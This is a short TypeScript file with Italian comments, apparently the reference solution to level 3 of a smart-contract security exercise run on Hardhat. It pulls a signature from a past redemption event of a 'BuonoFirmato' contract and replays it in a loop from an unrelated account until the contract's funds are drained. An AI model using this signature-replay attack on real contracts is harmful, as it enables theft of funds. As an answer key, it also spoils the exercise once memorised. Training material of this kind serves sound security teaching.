import type { HardhatEthers } from "@nomicfoundation/hardhat-ethers/types";

/**
 * Soluzione di riferimento del livello 3: legge la firma dall'evento BuonoRiscattato e la riusa
 * finché il fondo dell'istanza non basta più.
 *
 * `ethers` arriva da chi chiama: una connessione creata qui, sulla rete in memoria, sarebbe
 * un'altra catena e non vedrebbe l'istanza.
 *
 * @param ethers connessione alla rete in cui si trova l'istanza
 * @param indirizzo indirizzo del BuonoFirmato da svuotare
 * @returns quante volte la firma è stata riusata
 */
export async function riusaFirma(ethers: HardhatEthers, indirizzo: string): Promise<number> {
  // Account n. 1: lo studente, che non è né il firmatario né il destinatario del buono.
  const [, studente] = await ethers.getSigners();
  const buono = await ethers.getContractAt("BuonoFirmato", indirizzo, studente);

  const [evento] = await buono.queryFilter(buono.filters.BuonoRiscattato());
  if (evento === undefined) {
    throw new Error(`Nessun evento BuonoRiscattato per l'istanza ${indirizzo}: non c'è una firma da riusare.`);
  }
  const { destinatario, importo, firma } = evento.args;

  // Ogni giro toglie `importo` dal saldo, quindi il ciclo finisce.
  let riusi = 0;
  while ((await ethers.provider.getBalance(indirizzo)) >= importo) {
    const tx = await buono.riscatta(destinatario, importo, firma);
    await tx.wait();
    riusi++;
  }
  return riusi;
}
